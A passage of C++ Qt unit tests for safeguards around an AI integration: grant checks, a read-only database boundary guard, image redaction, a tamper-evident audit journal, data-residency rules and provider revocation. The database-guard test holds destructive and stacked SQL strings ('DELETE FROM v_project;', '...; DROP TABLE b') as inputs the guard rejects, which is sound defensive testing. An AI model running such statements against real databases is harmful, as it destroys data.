    QVERIFY(!sanitizedParams.contains(QStringLiteral("_allowed_folders")));
    QCOMPARE(stripped.size(), 4);

    // 3. Valid grant for allowed tools/list & read operation succeeds on real bridge IPC
    const QJsonObject okList = sendRpc({
        {QStringLiteral("id"), 3},
        {QStringLiteral("auth_grant_id"), QStringLiteral("grant-proj-10")},
        {QStringLiteral("method"), QStringLiteral("tools/list")},
        {QStringLiteral("params"), QJsonObject{}}
    });
    QCOMPARE(okList.value(QStringLiteral("ok")).toBool(), true);

    const QJsonObject okCall = sendRpc({
        {QStringLiteral("id"), 4},
        {QStringLiteral("auth_grant_id"), QStringLiteral("grant-proj-10")},
        {QStringLiteral("method"), QStringLiteral("tools/call")},
        {QStringLiteral("params"), QJsonObject{
            {QStringLiteral("name"), QStringLiteral("get_context")},
            {QStringLiteral("arguments"), QJsonObject{}}
        }}
    });
    QVERIFY2(okCall.value(QStringLiteral("ok")).toBool(), qPrintable(QJsonDocument(okCall).toJson(QJsonDocument::Compact)));
    server.stop();

    // 4. Scheduled & background waiting task: cannot self-approve, and re-verifies permissions on resume
    guard.issueGrant({
        QStringLiteral("sched-grant-1"),
        QStringLiteral("scheduler-bot"),
        AiInvocationChannel::ScheduledTask,
        {QStringLiteral("export_cad")},
        {10},
        true,
        t0,
        t0 + 5000LL,
        false
    });
    QVERIFY(guard.suspendWaitingTask({
        QStringLiteral("wait-task-1"),
        AiInvocationChannel::ScheduledTask,
        QStringLiteral("sched-grant-1"),
        QStringLiteral("scheduler-bot"),
        QStringLiteral("export_cad"),
        10,
        true,
        true,
        t0
    }));

    // Self-approval attempt (by same principal or flag) is forbidden
    QCOMPARE(guard.resumeWaitingTask(QStringLiteral("wait-task-1"), QStringLiteral("scheduler-bot"), false, t0 + 1000).decisionCode,
             QStringLiteral("waiting_task_self_approval_forbidden"));
    QCOMPARE(guard.resumeWaitingTask(QStringLiteral("wait-task-1"), QStringLiteral("lead-engineer"), true, t0 + 1000).decisionCode,
             QStringLiteral("waiting_task_self_approval_forbidden"));

    // Grant expires while task is waiting -> resume re-check fails!
    const AiChannelAuthzDecision expiredResume = guard.resumeWaitingTask(
        QStringLiteral("wait-task-1"), QStringLiteral("lead-engineer"), false, t0 + 10000LL);
    QCOMPARE(expiredResume.allowed, false);
    QCOMPARE(expiredResume.decisionCode, QStringLiteral("reauth_failed_on_resume"));

    // Valid grant + distinct external approver succeeds
    guard.issueGrant({
        QStringLiteral("bg-grant-2"),
        QStringLiteral("bg-worker"),
        AiInvocationChannel::BackgroundWorker,
        {QStringLiteral("export_cad")},
        {10},
        true,
        t0,
        t0 + 60000LL,
        false
    });
    QVERIFY(guard.suspendWaitingTask({
        QStringLiteral("wait-task-2"),
        AiInvocationChannel::BackgroundWorker,
        QStringLiteral("bg-grant-2"),
        QStringLiteral("bg-worker"),
        QStringLiteral("export_cad"),
        10,
        true,
        true,
        t0
    }));
    const AiChannelAuthzDecision okResume = guard.resumeWaitingTask(
        QStringLiteral("wait-task-2"), QStringLiteral("lead-engineer"), false, t0 + 1000LL);
    QCOMPARE(okResume.allowed, true);
    QCOMPARE(okResume.decisionCode, QStringLiteral("authorized"));
}

namespace {

class MockBoundedHostExecutor final : public IAiBoundedHostDbExecutor
{
public:
    int callCount = 0;
    int lastMaxRows = 0;
    int lastTimeoutMs = 0;
    int returnForeignProjectId = 0;
    int fakeElapsedMs = 15;
    int generateRows = 5;

    bool executeBoundedOp(AiBoundedHostQueryOp,
                          int projectId,
                          const QJsonObject &,
                          int effectiveMaxRows,
                          int effectiveTimeoutMs,
                          QJsonArray &rowsOut,
                          int &elapsedMsOut,
                          QString *) override
    {
        ++callCount;
        lastMaxRows = effectiveMaxRows;
        lastTimeoutMs = effectiveTimeoutMs;
        elapsedMsOut = fakeElapsedMs;
        for (int i = 0; i < generateRows; ++i) {
            rowsOut.append(QJsonObject{
                {QStringLiteral("row_id"), i + 1},
                {QStringLiteral("project_id"), returnForeignProjectId > 0 ? returnForeignProjectId : projectId}
            });
        }
        return true;
    }
};

} // namespace

void tst_AiSecurity::testSec06HostBridgeDbBoundaryParameterizedCapsAndSqlDefaultOff()
{
    AiHostDbBoundaryConfig cfg = AiHostDbBoundaryConfig::makeDefaultForProject(42);
    cfg.maxRows = 10;
    cfg.maxTimeoutMs = 1000;
    QCOMPARE(cfg.allowArbitrarySqlTool, false);
    QCOMPARE(cfg.readOnlyRole, true);

    MockBoundedHostExecutor mockHost;
    mockHost.generateRows = 15;

    // 1. Bounded parameterized request within project succeeds & enforces row cap / timeout cap
    AiBoundedHostQueryRequest validReq;
    validReq.operation = AiBoundedHostQueryOp::ListProjectDocuments;
    validReq.projectId = 42;
    validReq.requestedLimit = 9999;    // Must be clamped to cfg.maxRows (10)
    validReq.requestedTimeoutMs = 60000; // Must be clamped to cfg.maxTimeoutMs (1000)

    const AiBoundedHostQueryResult okRes = AiHostDbBoundaryGuard::executeBoundedQuery(validReq, cfg, &mockHost);
    QCOMPARE(okRes.ok, true);
    QCOMPARE(okRes.decisionCode, QStringLiteral("bounded_query_succeeded"));
    QCOMPARE(okRes.effectiveMaxRows, 10);
    QCOMPARE(okRes.effectiveTimeoutMs, 1000);
    QCOMPARE(okRes.rows.size(), 10);
    QCOMPARE(okRes.truncatedToRowCap, true);
    QCOMPARE(mockHost.callCount, 1);

    // 2. Arbitrary SQL blocked by default (mock host never called)
    AiBoundedHostQueryRequest rawSqlReq = validReq;
    rawSqlReq.rawSqlAttempt = QStringLiteral("SELECT * FROM v_project WHERE id = 42");
    const AiBoundedHostQueryResult sqlDefaultBlocked = AiHostDbBoundaryGuard::executeBoundedQuery(rawSqlReq, cfg, &mockHost);
    QCOMPARE(sqlDefaultBlocked.ok, false);
    QCOMPARE(sqlDefaultBlocked.decisionCode, QStringLiteral("arbitrary_sql_disabled_by_default"));
    QCOMPARE(mockHost.callCount, 1);

    // Even if SQL inspection were explicitly enabled, DML/DDL/multi-statements stay forbidden
    AiHostDbBoundaryConfig sqlEnabledCfg = cfg;
    sqlEnabledCfg.allowArbitrarySqlTool = true;
    QCOMPARE(AiHostDbBoundaryGuard::inspectRawSqlAttempt(QStringLiteral("DELETE FROM v_project;"), sqlEnabledCfg).decisionCode,
             QStringLiteral("forbidden_sql_statement"));
    QCOMPARE(AiHostDbBoundaryGuard::inspectRawSqlAttempt(QStringLiteral("SELECT * FROM a; DROP TABLE b"), sqlEnabledCfg).decisionCode,
             QStringLiteral("forbidden_sql_statement"));

    // 3. Cross-project & out-of-contract operation blocked before reaching host
    AiBoundedHostQueryRequest crossProj = validReq;
    crossProj.projectId = 999;
    QCOMPARE(AiHostDbBoundaryGuard::executeBoundedQuery(crossProj, cfg, &mockHost).decisionCode,
             QStringLiteral("cross_project_query_blocked"));

    AiHostDbBoundaryConfig narrowCfg = cfg;
    narrowCfg.allowedOperations.remove(static_cast<int>(AiBoundedHostQueryOp::FetchDocumentRevision));
    AiBoundedHostQueryRequest unlistedOp = validReq;
    unlistedOp.operation = AiBoundedHostQueryOp::FetchDocumentRevision;
    QCOMPARE(AiHostDbBoundaryGuard::executeBoundedQuery(unlistedOp, narrowCfg, &mockHost).decisionCode,
             QStringLiteral("operation_outside_host_contract"));
    QCOMPARE(mockHost.callCount, 1);

    // 4. Non-read-only role rejected, host timeout rejected, and foreign-project row leak rejected
    AiHostDbBoundaryConfig writableCfg = cfg;
    writableCfg.readOnlyRole = false;
    QCOMPARE(AiHostDbBoundaryGuard::executeBoundedQuery(validReq, writableCfg, &mockHost).decisionCode,
             QStringLiteral("least_privilege_read_only_required"));

    mockHost.fakeElapsedMs = 2500;
    QCOMPARE(AiHostDbBoundaryGuard::executeBoundedQuery(validReq, cfg, &mockHost).decisionCode,
             QStringLiteral("query_timeout_exceeded"));

    mockHost.fakeElapsedMs = 10;
    mockHost.returnForeignProjectId = 777;
    QCOMPARE(AiHostDbBoundaryGuard::executeBoundedQuery(validReq, cfg, &mockHost).decisionCode,
             QStringLiteral("cross_project_result_rejected"));

    // 5. Real-host pre-integration verification checklist is non-empty
    const QJsonArray checklist = AiHostDbBoundaryGuard::realHostVerificationChecklist();
    QVERIFY(checklist.size() >= 4);
}

void tst_AiSecurity::testSec07VisionRedactionRotationsMetadataThumbnailsAndFailClosed()
{
    const QSize baseSize(200, 120);
    const QRect stampRect(130, 80, 50, 28);
    const QRect sigRect(20, 85, 40, 20);

    QImage baseImg(baseSize, QImage::Format_ARGB32);
    baseImg.fill(Qt::white);
    {
        QPainter p(&baseImg);
        p.fillRect(QRect(20, 15, 90, 20), QColor(40, 40, 40)); // Allowed technical diagram box
        p.fillRect(stampRect, QColor(235, 20, 20));            // Synthetic red stamp (must never leak)
        p.fillRect(sigRect, QColor(20, 20, 235));              // Synthetic blue signature (must never leak)
    }
    baseImg.setText(QStringLiteral("Author"), QStringLiteral("SYNTH_SIGNER_PRIVATE"));
    baseImg.setText(QStringLiteral("Comment"), QStringLiteral("Secret path C:\\Secret\\dwg.dwg"));

    QImage thumb(QSize(32, 20), QImage::Format_ARGB32);
    thumb.fill(QColor(235, 20, 20));

    AiScopedDlpReleaseVault vault({QStringLiteral("proj-v"), QStringLiteral("sess-v"), 1700000000000LL, 60000LL});
    vault.registerSensitiveValue(QStringLiteral("SIGNER"), QStringLiteral("SYNTH_SIGNER_PRIVATE"), 1700000000000LL);

    auto countForbiddenColorPixels = [](const QImage &img) -> int {
        int bad = 0;
        for (int y = 0; y < img.height(); ++y) {
            for (int x = 0; x < img.width(); ++x) {
                const QColor c = img.pixelColor(x, y);
                // Check for bright red stamp or bright blue signature remnants
                if ((c.red() > 180 && c.green() < 80 && c.blue() < 80) ||
                    (c.blue() > 180 && c.red() < 80 && c.green() < 80)) {
                    ++bad;
                }
            }
        }
        return bad;
    };

    // 1. Test rotations 0, 90, 180, 270: zero stamp/signature pixels survive, metadata & thumbnail stripped, text scrubbed
    for (int deg : {0, 90, 180, 270}) {
        QImage oriented = (deg == 0) ? baseImg : baseImg.transformed(QTransform().rotate(deg));
        oriented.setText(QStringLiteral("Author"), QStringLiteral("SYNTH_SIGNER_PRIVATE"));

        AiVisionArtifactInput in;
        in.artifactId = QStringLiteral("sheet-rot-%1").arg(deg);
        in.sourceImage = oriented;
        in.unrotatedSize = baseSize;
        in.rotationDegrees = deg;
        in.regions = {
            {stampRect, QStringLiteral("stamp"), 0.98},
            {sigRect, QStringLiteral("signature"), 0.96}
        };
        in.extractedTextLayer = QStringLiteral("Beam A-1 signed by SYNTH_SIGNER_PRIVATE file C:\\Confidential\\plan.pdf");
        in.embeddedMetadata = QJsonObject{
            {QStringLiteral("page_index"), 1},
            {QStringLiteral("dpi"), 300},
            {QStringLiteral("Author"), QStringLiteral("SYNTH_SIGNER_PRIVATE")},
            {QStringLiteral("Company"), QStringLiteral("Private Corp")}
        };
        in.embeddedThumbnail = thumb;
        in.layoutCertainty = 0.97;
        in.requestedMode = AiVisionHandlingMode::RedactedCopy;

        const AiVisionGateResult out = AiVisionPrivacyGate::processVisualArtifact(in, &vault);
        QCOMPARE(out.allowExternalSend, true);
        QCOMPARE(out.effectiveMode, AiVisionHandlingMode::RedactedCopy);
        QCOMPARE(out.decisionCode, QStringLiteral("redacted_visual_approved"));
        QCOMPARE(out.redactedRegionCount, 2);
        QCOMPARE(countForbiddenColorPixels(out.sanitizedImage), 0);
        QVERIFY(out.sanitizedImage.textKeys().isEmpty());
        QCOMPARE(out.hasEmbeddedThumbnail, false);
        QVERIFY(!out.sanitizedTextLayer.contains(QStringLiteral("SYNTH_SIGNER_PRIVATE")));
        QVERIFY(!out.sanitizedTextLayer.contains(QStringLiteral("C:\\Confidential")));
        QVERIFY(!out.sanitizedMetadata.contains(QStringLiteral("Author")));
        QVERIFY(!out.sanitizedMetadata.contains(QStringLiteral("Company")));
        QCOMPARE(out.sanitizedMetadata.value(QStringLiteral("page_index")).toInt(), 1);
        QCOMPARE(out.userVisibleManifest.value(QStringLiteral("thumbnail_stripped")).toBool(), true);
        QCOMPARE(out.userVisibleManifest.value(QStringLiteral("redacted_regions")).toArray().size(), 2);
        QVERIFY(!out.sanitizedImageSha256.isEmpty());
    }

    // 2. Fail-closed on layout uncertainty (< 0.85): keeps image strictly local
    AiVisionArtifactInput uncertainIn;
    uncertainIn.artifactId = QStringLiteral("sheet-uncertain");
    uncertainIn.sourceImage = baseImg;
    uncertainIn.unrotatedSize = baseSize;
    uncertainIn.rotationDegrees = 0;
    uncertainIn.layoutCertainty = 0.55;
    uncertainIn.requestedMode = AiVisionHandlingMode::RedactedCopy;
    const AiVisionGateResult uncertainOut = AiVisionPrivacyGate::processVisualArtifact(uncertainIn, &vault);
    QCOMPARE(uncertainOut.allowExternalSend, false);
    QCOMPARE(uncertainOut.effectiveMode, AiVisionHandlingMode::LocalOnlyAnalysis);
    QCOMPARE(uncertainOut.decisionCode, QStringLiteral("uncertain_visual_kept_local"));
    QCOMPARE(uncertainOut.userVisibleManifest.value(QStringLiteral("visual_included")).toBool(), false);

    // 3. Explicit ExcludeVisual policy
    AiVisionArtifactInput excludeIn = uncertainIn;
    excludeIn.layoutCertainty = 0.99;
    excludeIn.requestedMode = AiVisionHandlingMode::ExcludeVisual;
    const AiVisionGateResult excludeOut = AiVisionPrivacyGate::processVisualArtifact(excludeIn, &vault);
    QCOMPARE(excludeOut.allowExternalSend, false);
    QCOMPARE(excludeOut.effectiveMode, AiVisionHandlingMode::ExcludeVisual);
    QCOMPARE(excludeOut.decisionCode, QStringLiteral("visual_excluded_by_policy"));
}

namespace {

class MockMandatorySink final : public IAiMandatoryAuditSink
{
public:
    bool healthy = true;
    bool acceptDelivery = true;
    QList<AiDecisionJournalRecord> delivered;

    bool isHealthy() const override { return healthy; }
    bool deliverRecord(const AiDecisionJournalRecord &rec, QString *errOut) override
    {
        if (!healthy || !acceptDelivery) {
            if (errOut) {
                *errOut = QStringLiteral("Simulated SIEM sink unavailable");
            }
            return false;
        }
        delivered.append(rec);
        return true;
    }
};

} // namespace

void tst_AiSecurity::testSec08TamperEvidentDecisionJournalRotationDedupAndMandatorySink()
{
    QTemporaryDir tmp;
    QVERIFY(tmp.isValid());
    const qint64 t0 = 1700200000000LL;
    MockMandatorySink sink;
    AiSecurityDecisionJournal journal(tmp.filePath(QStringLiteral("journal")), /*maxRecordsPerFile=*/2, &sink, true);

    // 1. Record denial, release, and allowance events (including rotation across maxRecordsPerFile=2)
    //    and ensure embedded secrets/URLs/paths in basis are scrubbed (zero confidential payload).
    const QString secretLiteral = QStringLiteral("SYNTH_SECRET_SHOULD_NEVER_ENTER_JOURNAL");
    QCOMPARE(journal.recordDecision({
        QStringLiteral("evt-1"), QStringLiteral("op-send-1"),
        QStringLiteral("local_pilot_outbound_blocked url=https://secret.local/api secret=%1").arg(secretLiteral),
        QStringLiteral("sec-v2"), QStringLiteral("restricted"), QStringLiteral("blocked"), QStringLiteral("chat"), t0
    }).ok, true);

    QCOMPARE(journal.recordDecision({
        QStringLiteral("evt-2"), QStringLiteral("op-rel-2"),
        QStringLiteral("controlled_release_verified file=C:\\Secret\\doc.docx"),
        QStringLiteral("sec-v2"), QStringLiteral("confidential"), QStringLiteral("released"), QStringLiteral("release_gate"), t0 + 10
    }).ok, true);

    QCOMPARE(journal.recordDecision({
        QStringLiteral("evt-3"), QStringLiteral("op-read-3"),
        QStringLiteral("authorized_local_read"),
        QStringLiteral("sec-v2"), QStringLiteral("internal"), QStringLiteral("allowed"), QStringLiteral("bridge_ipc"), t0 + 20
    }).ok, true);

    QCOMPARE(journal.rotatedSegmentCount(), 1);
    QCOMPARE(journal.uniqueDecisionCount(), 3);
    QCOMPARE(journal.outcomeCount(QStringLiteral("blocked")), 1);
    QCOMPARE(journal.outcomeCount(QStringLiteral("released")), 1);
    QCOMPARE(sink.delivered.size(), 3);

    // 2. Duplicate event_id delivery does NOT append or double-count!
    const AiJournalAppendResult dup = journal.recordDecision({
        QStringLiteral("evt-2"), QStringLiteral("op-rel-2"), QStringLiteral("controlled_release_verified"),
        QStringLiteral("sec-v2"), QStringLiteral("confidential"), QStringLiteral("released"), QStringLiteral("release_gate"), t0 + 30
    });
    QCOMPARE(dup.ok, true);
    QCOMPARE(dup.duplicate, true);
    QCOMPARE(dup.decisionCode, QStringLiteral("duplicate_event_deduplicated"));
    QCOMPARE(journal.uniqueDecisionCount(), 3);
    QCOMPARE(journal.outcomeCount(QStringLiteral("released")), 1);
    QCOMPARE(sink.delivered.size(), 3);

    // 3. Export explains block and release cleanly and contains ZERO confidential literals
    const QJsonArray exported = journal.exportEventsJson(1, 10);
    QCOMPARE(exported.size(), 3);
    const QByteArray exportedBytes = QJsonDocument(exported).toJson(QJsonDocument::Compact);
    QVERIFY(!exportedBytes.contains(secretLiteral.toUtf8()));
    QVERIFY(!exportedBytes.contains("C:\\Secret"));
    QVERIFY(!exportedBytes.contains("https://secret.local"));
    QCOMPARE(exported.at(0).toObject().value(QStringLiteral("outcome")).toString(), QStringLiteral("blocked"));
    QCOMPARE(exported.at(1).toObject().value(QStringLiteral("outcome")).toString(), QStringLiteral("released"));

    // 4. Integrity valid before tamper
    const AiJournalIntegrityReport validRep = journal.verifyChainIntegrity();
    QCOMPARE(validRep.valid, true);
    QCOMPARE(validRep.tamperDetected, false);
    QCOMPARE(validRep.verifiedRecordCount, 3);
    QCOMPARE(validRep.rotatedSegmentCount, 1);

    // 5. Unavailable mandatory sink -> fails closed!
    sink.healthy = false;
    const AiJournalAppendResult sinkDown = journal.recordDecision({
        QStringLiteral("evt-4"), QStringLiteral("op-4"), QStringLiteral("allowed_test"),
        QStringLiteral("sec-v2"), QStringLiteral("confidential"), QStringLiteral("allowed"), QStringLiteral("chat"), t0 + 40
    });
    QCOMPARE(sinkDown.ok, false);
    QCOMPARE(sinkDown.decisionCode, QStringLiteral("mandatory_audit_sink_unavailable"));
    QCOMPARE(journal.uniqueDecisionCount(), 3);

    // 6. Tamper with rotated segment seq 2 on disk and verify sequence/hash chain detection
    const QString seg1Path = tmp.filePath(QStringLiteral("journal/decision_journal.seg0001.jsonl"));
    QFile segFile(seg1Path);
    QVERIFY(segFile.open(QIODevice::ReadWrite));
    QByteArray segData = segFile.readAll();
    segData.replace("\"released\"", "\"allowed\""); // Tamper without updating hash
    segFile.seek(0);
    segFile.write(segData);
    segFile.resize(segData.size());
    segFile.close();

    const AiJournalIntegrityReport tamperedRep = journal.verifyChainIntegrity();
    QCOMPARE(tamperedRep.valid, false);
    QCOMPARE(tamperedRep.tamperDetected, true);
    QCOMPARE(tamperedRep.brokenAtSequence, qint64(2));
}

void tst_AiSecurity::testSec09DataResidencyZonesLanguageDecouplingAndNerCorpusMetrics()
{
    AiResidencyPolicyProfile corpPolicy;
    corpPolicy.profileId = QStringLiteral("corp-strict-ru");
    corpPolicy.allowedZones = {QStringLiteral("RU-LOCAL"), QStringLiteral("CORP-ONPREM")};
    corpPolicy.allowedCategories = {QStringLiteral("PROJECT_MARK"), QStringLiteral("COORDINATE")};
    corpPolicy.maxRetentionHours = 0; // ephemeral only

    // 1. Unknown zone NEVER authorizes external call regardless of UI language or document country formatting!
    for (const QString &lang : {QStringLiteral("ru"), QStringLiteral("en"), QStringLiteral("de")}) {
        for (const QString &docCountry : {QStringLiteral("GOST-RU"), QStringLiteral("ANSI-US"), QStringLiteral("DIN-DE")}) {
            AiResidencyTransferRequest unkReq;
            unkReq.providerId = QStringLiteral("ext-unknown");
            unkReq.providerZone = QStringLiteral("UNKNOWN_CLOUD_REGION");
            unkReq.providerRetentionHours = 0;
            unkReq.dataCategories = {QStringLiteral("PROJECT_MARK")};
            unkReq.uiLanguage = lang;
            unkReq.documentCountryStandard = docCountry;
            const AiResidencyTransferDecision d = AiDataResidencyAndNerEvaluator::evaluateTransferResidency(unkReq, corpPolicy);
            QCOMPARE(d.allowed, false);
            QCOMPARE(d.decisionCode, QStringLiteral("unknown_residency_zone"));
            QCOMPARE(d.localeIgnoredForPolicy, true);

            // Disallowed EU zone even with RU UI language + GOST-RU formatting is still rejected identically
            AiResidencyTransferRequest euReq = unkReq;
            euReq.providerZone = QStringLiteral("EU-CENTRAL");
            const AiResidencyTransferDecision euDec = AiDataResidencyAndNerEvaluator::evaluateTransferResidency(euReq, corpPolicy);
            QCOMPARE(euDec.allowed, false);
            QCOMPARE(euDec.decisionCode, QStringLiteral("residency_zone_forbidden"));
        }
    }

    // Excessive retention and disallowed category also fail closed; valid CORP-ONPREM succeeds regardless of en/ANSI-US locale
    AiResidencyTransferRequest retReq;
    retReq.providerId = QStringLiteral("corp-local");
    retReq.providerZone = QStringLiteral("CORP-ONPREM");
    retReq.providerRetentionHours = 24;
    retReq.dataCategories = {QStringLiteral("PROJECT_MARK")};
    retReq.uiLanguage = QStringLiteral("ru");
    retReq.documentCountryStandard = QStringLiteral("GOST-RU");
    QCOMPARE(AiDataResidencyAndNerEvaluator::evaluateTransferResidency(retReq, corpPolicy).decisionCode,
             QStringLiteral("retention_exceeds_policy"));

    retReq.providerRetentionHours = 0;
    retReq.uiLanguage = QStringLiteral("en");
    retReq.documentCountryStandard = QStringLiteral("ANSI-US");
    QCOMPARE(AiDataResidencyAndNerEvaluator::evaluateTransferResidency(retReq, corpPolicy).allowed, true);

    // 2. Expanded synthetic local NER evaluation reporting per-category TP, misses (FN), and false positives (FP)
    QList<AiNerLabeledSample> corpus = AiDataResidencyAndNerEvaluator::buildBuiltInIndependentCorpus();
    // Add an extra sample containing an intentional false-positive trigger & one custom-missed pattern to verify metrics reporting
    corpus.append({
        QStringLiteral("custom-dict-eval"),
        QStringLiteral("Custom mark ШП-DICT-01 and missed informal code XYZ-99."),
        {
            {AiNerCategory::ProjectMark, QStringLiteral("ШП-DICT-01")},
            {AiNerCategory::ProjectMark, QStringLiteral("XYZ-99")}
        }
    });

    const AiNerCorpusEvaluationReport report = AiDataResidencyAndNerEvaluator::evaluateIndependentCorpus(
        corpus, {QStringLiteral("ШП-DICT-01")});
    QCOMPARE(report.perCategory.size(), 4);

    bool checkedProjectMarkMetrics = false;
    for (const AiNerCategoryMetrics &m : report.perCategory) {
        if (m.category == AiNerCategory::Pii) {
            QCOMPARE(m.truePositives, 5);
            QCOMPARE(m.falseNegatives, 0);
            QCOMPARE(m.falsePositives, 0);
        } else if (m.category == AiNerCategory::Secret) {
            QCOMPARE(m.truePositives, 3);
            QCOMPARE(m.falseNegatives, 0);
            QCOMPARE(m.falsePositives, 0);
        } else if (m.category == AiNerCategory::Coordinate) {
            QCOMPARE(m.truePositives, 3);
            QCOMPARE(m.falseNegatives, 0);
            QCOMPARE(m.falsePositives, 0);
        } else if (m.category == AiNerCategory::ProjectMark) {
            checkedProjectMarkMetrics = true;
            QVERIFY(m.truePositives >= 4);
            QCOMPARE(m.falseNegatives, 1); // XYZ-99 explicitly reported as miss!
            QVERIFY(m.missedExamples.contains(QStringLiteral("XYZ-99")));
        }
    }
    QVERIFY(checkedProjectMarkMetrics);
    QVERIFY(report.macroRecall > 0.90);
}

void tst_AiSecurity::testSec10ProviderQualificationAdminGateRiskMatrixAndMidSessionRevocation()
{
    const qint64 t0 = 1700300000000LL;
    const QString providerId = QStringLiteral("corp-llm-v1");

    AiProviderQualificationController qual;
    qual.registerProfile(providerId, {
        {QStringLiteral("ext_chat_primary"), false, QStringLiteral("SecurityLead"), QStringLiteral("AiPrivacyShield::setRuntimeProfile(LocalPilot)"),
         {QStringLiteral("metadata_size_leakage"), QStringLiteral("operator_endpoint_availability")}},
        {QStringLiteral("ext_vision_redacted"), false, QStringLiteral("CadTeamLead"), QStringLiteral("AiVisionPrivacyGate::setMode(LocalOnly)"),
         {QStringLiteral("unmarked_handwritten_margin_notes")}}
    });

    // 1. Before anonymized dataset evaluation & admin attestation, profile is disabled
    QCOMPARE(qual.isProfileEnabled(providerId, t0), false);
    const AiActiveProviderSession unqualSess = qual.openSession(providerId, QStringLiteral("sess-pre"), t0);
    QCOMPARE(qual.evaluateNextSessionRequest(unqualSess, QStringLiteral("ext_chat_primary"), t0).decisionCode,
             QStringLiteral("profile_not_qualified"));

    // Anonymized dataset passes, but still cannot enable without admin attestation!
    const QByteArray datasetSha = QCryptographicHash::hash(QByteArrayLiteral("ANONYMIZED_EVAL_CORPUS_V1"), QCryptographicHash::Sha256).toHex();
    QCOMPARE(qual.recordAnonymizedDatasetCheck(providerId, true, datasetSha), true);
    QCOMPARE(qual.isProfileEnabled(providerId, t0), false);

    // Partial admin attestation (missing zero-training confirmation) is rejected
    AiAdminHostingAttestation partialAtt;
    partialAtt.adminId = QStringLiteral("sec-admin-1");
    partialAtt.hostingJurisdictionConfirmed = true;
    partialAtt.zeroTrainingRetentionConfirmed = false;
    partialAtt.attestedAtUtcMs = t0;
    partialAtt.expiresAtUtcMs = t0 + 86400000LL;
    partialAtt.ticketRef = QStringLiteral("CHG-1042");
    QCOMPARE(qual.recordAdminAttestation(providerId, partialAtt, t0), false);
    QCOMPARE(qual.isProfileEnabled(providerId, t0), false);

    // 2. Complete valid admin attestation -> profile becomes AdminApproved, active session opens & request #1 succeeds
    AiAdminHostingAttestation fullAtt = partialAtt;
    fullAtt.zeroTrainingRetentionConfirmed = true;
    QCOMPARE(qual.recordAdminAttestation(providerId, fullAtt, t0), true);
    QCOMPARE(qual.isProfileEnabled(providerId, t0 + 100), true);

    const AiActiveProviderSession activeSess = qual.openSession(providerId, QStringLiteral("sess-live-1"), t0 + 100);
    const AiProviderRequestGateDecision req1 = qual.evaluateNextSessionRequest(activeSess, QStringLiteral("ext_chat_primary"), t0 + 200);
    QCOMPARE(req1.allowed, true);
    QCOMPARE(req1.decisionCode, QStringLiteral("qualified_channel_allowed"));

    // Reproducible channel & restriction matrix (note external_review_status is tracked separately)
    const QJsonObject matrix1 = qual.buildChannelAndRestrictionMatrixJson(providerId, t0 + 200);
    const QJsonObject matrix2 = qual.buildChannelAndRestrictionMatrixJson(providerId, t0 + 200);
    QCOMPARE(QJsonDocument(matrix1).toJson(QJsonDocument::Compact),
             QJsonDocument(matrix2).toJson(QJsonDocument::Compact));
    QCOMPARE(matrix1.value(QStringLiteral("external_review_status")).toString(), QStringLiteral("evaluated_separately"));
    QCOMPARE(matrix1.value(QStringLiteral("channels")).toArray().size(), 2);
    QVERIFY(!matrix1.value(QStringLiteral("channels")).toArray().first().toObject().value(QStringLiteral("kill_switch")).toString().isEmpty());

    // 3. Revoke profile mid-session -> SAME active session is blocked on its very next request!
    QVERIFY(qual.revokeProfile(providerId, QStringLiteral("security_incident_drill"), t0 + 300));
    QCOMPARE(qual.isProfileEnabled(providerId, t0 + 301), false);
    const AiProviderRequestGateDecision req2AfterRevoke = qual.evaluateNextSessionRequest(
        activeSess, QStringLiteral("ext_chat_primary"), t0 + 301);
    QCOMPARE(req2AfterRevoke.allowed, false);
    QCOMPARE(req2AfterRevoke.decisionCode, QStringLiteral("provider_revoked_mid_session"));
}

namespace {

class MockEnterpriseSiemSink final : public IAiEnterpriseSiemSink
{
public:
    QStringList cefEvents;
    QList<QJsonObject> ocsfEvents;

    bool transmitEvent(const QString &cefLine, const QJsonObject &ocsfJson, QString *) override
    {
        cefEvents.append(cefLine);
        ocsfEvents.append(ocsfJson);
        return true;
    }
};

} // namespace

void tst_AiSecurity::testSec11SecondOsPortabilityDrillsFallbackAndSiemIntegration()
{
    QTemporaryDir tmp;
    QVERIFY(tmp.isValid());
    const qint64 t0 = 1700400000000LL;

    // 1. Second-OS release profile contains ONLY channels that passed qualification
    const QStringList allChannels = {
        QStringLiteral("local_offline_core"),
        QStringLiteral("ext_chat_qualified"),
        QStringLiteral("unqualified_experimental_web"),
        QStringLiteral("raw_sql_debug_channel")
    };
    const QStringList qualifiedChannels = {
        QStringLiteral("local_offline_core"),
        QStringLiteral("ext_chat_qualified")
    };

    const AiPortableReleaseProfile linuxNoKeyring = AiPortableSecretAndSiemAdapter::buildSecondOsReleaseProfile(
        AiTargetOsPlatform::LinuxSecretService, /*osProtectedStoreAvailable=*/false, allChannels, qualifiedChannels);
    QCOMPARE(linuxNoKeyring.qualifiedReleaseChannels, qualifiedChannels);
    QVERIFY(!linuxNoKeyring.qualifiedReleaseChannels.contains(QStringLiteral("unqualified_experimental_web")));
    QVERIFY(!linuxNoKeyring.qualifiedReleaseChannels.contains(QStringLiteral("raw_sql_debug_channel")));
    QCOMPARE(linuxNoKeyring.persistentSensitiveStorageAllowed, false);

    // Unavailable protected store -> persistent storage of sensitive data DISABLED (zero bytes on disk)
    AiDpapiOrMockKeyStore osStore(/*simulatedAvailable=*/false, false);
    const QString blockedPath = tmp.filePath(QStringLiteral("posix_no_keyring/key_ref.json"));
    const AiStorageOpResult noPersist = AiPortableSecretAndSiemAdapter::persistSensitiveUnderOsProfile(
        linuxNoKeyring, blockedPath, QByteArrayLiteral("SYNTH_LINUX_SECRET"), &osStore);
    QCOMPARE(noPersist.ok, false);
    QCOMPARE(noPersist.decisionCode, QStringLiteral("protected_os_store_unavailable_persistence_disabled"));
    QVERIFY(!QFile::exists(blockedPath));

    // With Linux SecretService available -> qualified channels + sealed reference works
    const AiPortableReleaseProfile linuxKeyringOk = AiPortableSecretAndSiemAdapter::buildSecondOsReleaseProfile(
        AiTargetOsPlatform::LinuxSecretService, /*osProtectedStoreAvailable=*/true, allChannels, qualifiedChannels);
    QCOMPARE(linuxKeyringOk.persistentSensitiveStorageAllowed, true);
    osStore.setSimulatedAvailable(true);
    const QString okKeyRefPath = tmp.filePath(QStringLiteral("posix_keyring/key_ref.json"));
    QVERIFY(AiPortableSecretAndSiemAdapter::persistSensitiveUnderOsProfile(
                linuxKeyringOk, okKeyRefPath, QByteArrayLiteral("SYNTH_LINUX_SECRET"), &osStore)
                .ok);

